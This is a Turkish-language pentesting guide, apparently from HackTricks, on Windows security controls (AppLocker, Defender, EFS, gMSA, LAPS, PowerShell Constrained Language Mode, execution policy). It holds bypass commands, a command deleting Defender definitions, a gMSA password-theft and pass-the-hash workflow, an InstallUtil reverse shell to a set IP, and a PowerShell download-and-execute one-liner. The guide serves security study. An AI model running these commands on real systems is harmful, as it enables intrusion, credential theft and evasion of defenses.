# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows Güvenlik Denetimleri

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker İlkesi

Uygulama izin listesi, bir sistemde bulunmasına ve çalıştırılmasına izin verilen onaylı yazılım uygulamalarının veya yürütülebilir dosyaların listesidir. Amaç, ortamı zararlı kötü amaçlı yazılımlardan ve kuruluşun belirli iş gereksinimlerine uymayan onaylanmamış yazılımlardan korumaktır.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker), Microsoft'un **uygulama izin listesi çözümüdür** ve sistem yöneticilerine kullanıcıların **hangi uygulamaları ve dosyaları çalıştırabileceği** üzerinde denetim sağlar. Yürütülebilir dosyalar, betikler, Windows Installer dosyaları, DLL'ler, paketlenmiş uygulamalar ve paketlenmiş uygulama yükleyicileri üzerinde **ayrıntılı denetim** sağlar.\
Kuruluşların **cmd.exe ve PowerShell.exe'yi engellemesi** ve belirli dizinlere yazma erişimini kısıtlaması yaygındır; **ancak bunların tümü atlatılabilir**.

### <span class="translation-source-anchor" id="check"></span>Kontrol

Kara listeye/izin listesine alınan dosyaları ve uzantıları kontrol edin:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Bu kayıt defteri yolu, AppLocker tarafından uygulanan yapılandırmaları ve ilkeleri içerir; sistemde yürürlükte olan geçerli kural kümesini gözden geçirmenin bir yolunu sunar:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Atlatma

- AppLocker İlkesini atlatmak için kullanılabilecek **yazılabilir klasörler** : AppLocker `C:\Windows\System32` veya `C:\Windows` içindeki herhangi bir şeyin çalıştırılmasına izin veriyorsa, **yazılabilir klasörler** vardır ve bunları **bu kısıtlamayı atlatmak** için kullanabilirsiniz.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Yaygın olarak **güvenilen** [**"LOLBAS"**](https://lolbas-project.github.io/) ikili dosyaları da AppLocker'ı atlatmaya yardımcı olabilir.
- **Kötü yazılmış kurallar da atlatılabilir**
  - Örneğin, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, herhangi bir yerde **`allowed` adında bir klasör** oluşturabilirsiniz; buna izin verilir.
  - Kuruluşlar genellikle **`%System32%\WindowsPowerShell\v1.0\powershell.exe` yürütülebilir dosyasını engellemeye** odaklanır, ancak `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` veya `PowerShell_ISE.exe` gibi **diğer** [**PowerShell yürütülebilir dosyası konumlarını**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations) gözden kaçırır.
- Bir sisteme getirebileceği ek yük ve hiçbir şeyin bozulmayacağından emin olmak için gereken test miktarı nedeniyle **DLL denetimi çok nadiren etkinleştirilir** . Bu nedenle **DLL'leri arka kapı olarak kullanmak AppLocker'ı atlatmaya yardımcı olur**.
- Herhangi bir işlemde PowerShell kodunu **çalıştırmak** ve AppLocker'ı atlatmak için [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) veya [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) kullanabilirsiniz. Daha fazla bilgi için şuraya bakın: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Kimlik Bilgilerinin Depolanması

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Güvenlik Hesapları Yöneticisi (SAM)

Yerel kimlik bilgileri bu dosyada bulunur; parolalar karma değerleri olarak saklanır.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Yerel Güvenlik Yetkilisi (LSA) - LSASS

Bu alt sistemin **belleğinde** , Tek Oturum Açma amacıyla **kimlik bilgileri** (karma hâlinde) **saklanır** .\
**LSA** , yerel **güvenlik ilkesini** (parola ilkesi, kullanıcı izinleri...), **kimlik doğrulamayı**, **erişim belirteçlerini**... yönetir.\
Sağlanan kimlik bilgilerini (yerel oturum açma için) **SAM** dosyasında **denetleyen** ve bir etki alanı kullanıcısının kimliğini doğrulamak için **etki alanı denetleyicisiyle** **iletişim kuran** LSA olacaktır.

**LSASS işleminin** içinde **kimlik bilgileri** **saklanır** : Kerberos biletleri, NT ve LM karmaları, kolayca çözülebilen parolalar.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA sırları

LSA bazı kimlik bilgilerini diske kaydedebilir:

- Active Directory bilgisayar hesabının parolası (etki alanı denetleyicisine erişilemiyor).
- Windows hizmeti hesaplarının parolaları
- Zamanlanmış görevlerin parolaları
- Diğerleri (IIS uygulamalarının parolaları...)

### NTDS.dit

Active Directory'nin veritabanıdır. Yalnızca Etki Alanı Denetleyicilerinde bulunur.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender), Windows 10 ve Windows 11'de ve Windows Server sürümlerinde bulunan bir antivirüstür. **`WinPEAS`** gibi yaygın sızma testi araçlarını **engeller** . Ancak bu **korumaları atlatmanın** yolları vardır.

### <span class="translation-source-anchor" id="check-1"></span>Kontrol

**Defender** 'ın **durumunu** denetlemek için PS cmdlet'i **`Get-MpComputerStatus`** komutunu çalıştırabilirsiniz (**`RealTimeProtectionEnabled`** değerini kontrol ederek etkin olup olmadığını öğrenin):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Listelemek için şunu da çalıştırabilirsiniz:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Şifrelenmiş Dosya Sistemi (EFS)

EFS, **Dosya Şifreleme Anahtarı (FEK)** olarak bilinen bir **simetrik anahtar** kullanarak dosyaları şifreleme yoluyla korur. Bu anahtar, kullanıcının **açık anahtarıyla** şifrelenir ve şifrelenmiş dosyanın $EFS **alternatif veri akışında** saklanır. Şifre çözme gerektiğinde, $EFS akışındaki FEK'nin şifresini çözmek için kullanıcının dijital sertifikasına karşılık gelen **özel anahtar** kullanılır. Daha fazla ayrıntıya [buradan](https://en.wikipedia.org/wiki/Encrypting_File_System) ulaşabilirsiniz.

**Kullanıcının başlatmadığı şifre çözme senaryoları** şunlardır:

- Dosyalar veya klasörler [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table) gibi EFS kullanmayan bir dosya sistemine taşındığında şifreleri otomatik olarak çözülür.
- SMB/CIFS protokolü üzerinden ağ üzerinden gönderilen şifreli dosyaların şifresi, iletilmeden önce çözülür.

Bu şifreleme yöntemi, dosya sahibinin şifrelenmiş dosyalara **şeffaf erişmesini** sağlar. Ancak yalnızca sahibin parolasını değiştirmek ve oturum açmak, dosyaların şifresini çözmeye yetmez.

**Önemli Noktalar**:

- EFS, kullanıcının açık anahtarıyla şifrelenen simetrik bir FEK kullanır.
- Şifre çözme işleminde, FEK'ye erişmek için kullanıcının özel anahtarı kullanılır.
- FAT32'ye kopyalama veya ağ üzerinden aktarım gibi belirli koşullarda şifre çözme otomatik olarak gerçekleşir.
- Şifrelenmiş dosyalara, ek bir işlem yapmadan dosyanın sahibi erişebilir.

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS bilgilerini denetle

Bir **kullanıcının** bu **hizmeti** **kullanıp kullanmadığını** , şu yolun mevcut olup olmadığını denetleyerek kontrol edin:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

cipher /c \<file> komutunu kullanarak dosyaya **kimin** **erişimi** olduğunu denetleyin\
Bir klasördeki tüm dosyaları **şifrelemek** ve **şifrelerini çözmek** için `cipher /e` ve `cipher /d` komutlarını da kullanabilirsiniz.

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS dosyalarının şifresini çözme

#### <span class="translation-source-anchor" id="being-authority-system"></span>SYSTEM yetkisine sahip olma

Bu yöntem, **kurban kullanıcının** ana bilgisayarda bir **işlem** **çalıştırıyor** olmasını gerektirir. Durum buysa, `meterpreter` oturumlarını kullanarak kullanıcının işlemine ait belirteci taklit edebilirsiniz (`incognito`'daki `impersonate_token`). Ya da kullanıcının işlemine `migrate` yapabilirsiniz.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Kullanıcının parolasını bilme

Mimikatz belgelerinde, parola biliniyorsa kullanıcının sertifika/özel anahtar materyalinin nasıl içe aktarılacağı ve EFS korumalı dosyaların şifresinin nasıl çözüleceği açıklanır.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Grup Tarafından Yönetilen Hizmet Hesapları (gMSA)

Microsoft, BT altyapılarında hizmet hesaplarının yönetimini kolaylaştırmak için **Grup Tarafından Yönetilen Hizmet Hesaplarını (gMSA)** geliştirdi. Genellikle "**Parola süresi hiçbir zaman dolmaz**" ayarı etkin olan geleneksel hizmet hesaplarının aksine, gMSA'ler daha güvenli ve yönetilebilir bir çözüm sunar:

- **Otomatik Parola Yönetimi**: gMSA'ler, etki alanı veya bilgisayar ilkesine göre otomatik olarak değişen, 240 karakterlik karmaşık bir parola kullanır. Bu işlem, Microsoft'un Anahtar Dağıtım Hizmeti (KDC) tarafından yürütülür ve parolaların elle güncellenmesi gereğini ortadan kaldırır.
- **Gelişmiş Güvenlik**: Bu hesaplar kilitlenmeye karşı bağışıktır ve etkileşimli oturum açma işlemlerinde kullanılamaz; bu da güvenliklerini artırır.
- **Birden Çok Ana Bilgisayar Desteği**: gMSA'ler birden çok ana bilgisayar arasında paylaşılabilir; bu sayede birden fazla sunucuda çalışan hizmetler için idealdir.
- **Zamanlanmış Görev Yeteneği**: Yönetilen hizmet hesaplarının aksine, gMSA'lar zamanlanmış görevleri çalıştırmayı destekler.
- **Basitleştirilmiş SPN Yönetimi**: Bilgisayarın sAMaccount ayrıntılarında veya DNS adında değişiklik olduğunda sistem, Hizmet Asıl Adı'nı (SPN) otomatik olarak günceller ve SPN yönetimini basitleştirir.

gMSA parolaları LDAP özelliği _**msDS-ManagedPassword**_ içinde saklanır ve Etki Alanı Denetleyicileri (DC'ler) tarafından her 30 günde bir otomatik olarak sıfırlanır. [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) olarak bilinen şifrelenmiş veri bloğu olan bu parola, yalnızca yetkili yöneticiler ve gMSA'ların yüklü olduğu sunucular tarafından alınabilir; bu da güvenli bir ortam sağlar. Bu bilgilere erişmek için LDAPS gibi güvenli bir bağlantı gerekir veya bağlantının 'Sealing & Secure' ile kimliği doğrulanmış olmalıdır.

![gMSA parolasını almak için NTLM kimlik doğrulamasını aktarma](../../images/asd1.png)<sup>[[1]](#references)</sup>

Bu parolayı [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup> ile okuyabilirsiniz

```
/GMSAPasswordReader --AccountName jkohler
```

[**Arşivlenmiş özgün araştırmada daha fazla bilgi bulabilirsiniz**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

Aynı araştırma, aktarılan sorumlu `msDS-ManagedPassword` öğesini okumaya yetkili olduğunda bir **NTLM aktarma saldırısının** nasıl **gMSA parolasını** ele geçirebileceğini açıklıyor.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>gMSA yönetilen parolasını okumak için ACL zincirlemesinden yararlanma (GenericAll -> ReadGMSAPassword)

Birçok ortamda, düşük ayrıcalıklı kullanıcılar, yanlış yapılandırılmış nesne ACL'lerinden yararlanarak DC'yi ele geçirmeden gMSA sırlarına erişebilir:<sup>[[3]](#references)</sup>

- Denetleyebildiğiniz bir gruba (ör. GenericAll/GenericWrite aracılığıyla) bir gMSA üzerinde `ReadGMSAPassword` izni verilmiştir.
- Kendinizi bu gruba ekleyerek, LDAP üzerinden gMSA'nın `msDS-ManagedPassword` blob'unu okuma ve kullanılabilir NTLM kimlik bilgileri türetme hakkını elde edersiniz.

Tipik iş akışı:

1) BloodHound ile yolu keşfedin ve başlangıç noktası olan sorumlularınızı Owned olarak işaretleyin. Şu tür kenarları arayın:
   - GroupA GenericAll -> GroupB; GroupB ReadGMSAPassword -> gMSA

2) Denetlediğiniz ara gruba kendinizi ekleyin (bloodyAD ile örnek):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) LDAP üzerinden gMSA yönetilen parolasını okuyun ve NTLM karmasını türetin. NetExec, `msDS-ManagedPassword` öğesinin çıkarılmasını ve NTLM'ye dönüştürülmesini otomatikleştirir:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) NTLM karmasını kullanarak gMSA olarak kimlik doğrulaması yapın (açık metin parola gerekmez). Hesap Remote Management Users grubundaysa WinRM doğrudan çalışır:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- `msDS-ManagedPassword` LDAP okumaları için mühürleme gerekir (ör. LDAPS/imzalama+mühürleme). Araçlar bunu otomatik olarak yapar.
- gMSA'lara genellikle WinRM gibi yerel haklar verilir; yanal hareketi planlamak için grup üyeliğini (ör. Remote Management Users) doğrulayın.
- NTLM'yi kendiniz hesaplamak için yalnızca bloba ihtiyacınız varsa MSDS-MANAGEDPASSWORD_BLOB yapısına bakın.

Diğer bir ACL yolu, gMSA nesnesinin kendisinde yazma izni bulunmasıdır. `msDS-GroupMSAMembership`, hangi sorumluların yönetilen parolayı alabileceğine karar vermek için kullanılan güvenlik tanımlayıcısıdır. Şema GUID’si `888eedd6-ce04-df40-b462-b8a50e41ba38` değeridir. Denetiminizdeki bir grup için bu öznitelikte tanımlanmış tam bir `WriteProperty` ACE’si, okuyucu listesini değiştirmek için aday olabilir; ancak bu, zaten okuyucu olarak listelenmekten farklıdır. Bu yolu kullanılabilir kabul etmeden önce DACL’nin tamamını, reddetme ve devralınan ACE’leri ve etkin izinleri doğrulayın. Yeni bir grup üyeliği için parola okumayı denemeden önce belirtecin/oturumun da yenilenmesi gerekir.<sup>[[7]](#references)</sup>



## LAPS

**Local Administrator Password Solution (LAPS)**, [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899)’tan indirilebilir ve yerel Administrator parolalarının yönetilmesini sağlar. **Rastgele oluşturulan**, benzersiz ve **düzenli olarak değiştirilen** bu parolalar Active Directory’de merkezi olarak saklanır. Bu parolalara erişim, ACL’ler aracılığıyla yetkili kullanıcılarla sınırlandırılır. Yeterli izinler verildiğinde yerel yönetici parolalarını okuma olanağı sağlanır.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS Kısıtlı Dil Modu

PowerShell [**Kısıtlı Dil Modu**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/), PowerShell’i etkili bir şekilde kullanmak için gereken özelliklerin çoğunu **kısıtlar** ; örneğin COM nesnelerini engeller, yalnızca onaylanmış .NET türlerine izin verir ve XAML tabanlı iş akışlarını, PowerShell sınıflarını ve daha fazlasını devre dışı bırakır.

### <span class="translation-source-anchor" id="check-2"></span>**Kontrol et**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Atlatma

```bash
#Easy bypass
Powershell -version 2
```

Güncel Windows sürümlerinde bu atlatma yöntemi artık çalışmaz; ancak [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) kullanabilirsiniz.\
**Derlemek için şunları yapmanız gerekebilir:** **** _**Başvuru Ekle**_ -> _Gözat_ ->_Gözat_ -> ekleyin `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` ve **projeyi .Net4.5’e geçirin**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Doğrudan atlatma:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Ters kabuk:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Kısıtlı modu atlayarak herhangi bir işlemdeki Powershell kodunu **yürütmek** için [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) veya [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) kullanabilirsiniz. Daha fazla bilgi için şuraya bakın: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS Yürütme İlkesi

Varsayılan olarak **restricted (kısıtlı)** olarak ayarlanmıştır. Bu ilkeyi atlatmanın başlıca yolları:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Daha fazlasını [burada](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/) bulabilirsiniz<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Güvenlik Destek Sağlayıcısı Arayüzü (SSPI)

Kullanıcıların kimliğini doğrulamak için kullanılabilen API’dir.

SSPI, iletişim kuran iki makine için uygun kimlik doğrulama protokolünü seçer ve kullanılabiliyorsa Kerberos'u tercih eder. Bu protokoller, Windows'ta DLL olarak yüklenen Güvenlik Desteği Sağlayıcıları (SSP'ler) tarafından uygulanır; her iki eş de üzerinde anlaşılan sağlayıcıyı desteklemelidir.

### <span class="translation-source-anchor" id="main-ssps"></span>Başlıca SSP'ler

- **Kerberos**: Tercih edilen seçenek
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** ve **NTLMv2**: Uyumluluk amacıyla
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Web sunucuları ve LDAP; parola MD5 karması biçiminde
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL ve TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Kullanılacak protokolü (Kerberos veya NTLM; varsayılan Kerberos'tur) belirlemek için kullanılır.
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Anlaşma süreci birkaç yöntem ya da yalnızca bir yöntem sunabilir.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Kullanıcı Hesabı Denetimi

[Kullanıcı Hesabı Denetimi (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works), **yükseltilmiş ayrıcalık gerektiren işlemler için onay istemi** sunan bir özelliktir.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [gMSA için aktarma – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: WinRM için hak zincirleme yoluyla gMSA](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – AppLocker ve PowerShell Kısıtlı Dil Modu'nu atlatma](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – PowerShell yürütme ilkesini atlatmanın 15 yolu](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [nasıl yapılır ~ EFS dosyalarının şifresini çözme](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - ms-DS-GroupMSAMembership özniteliği](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
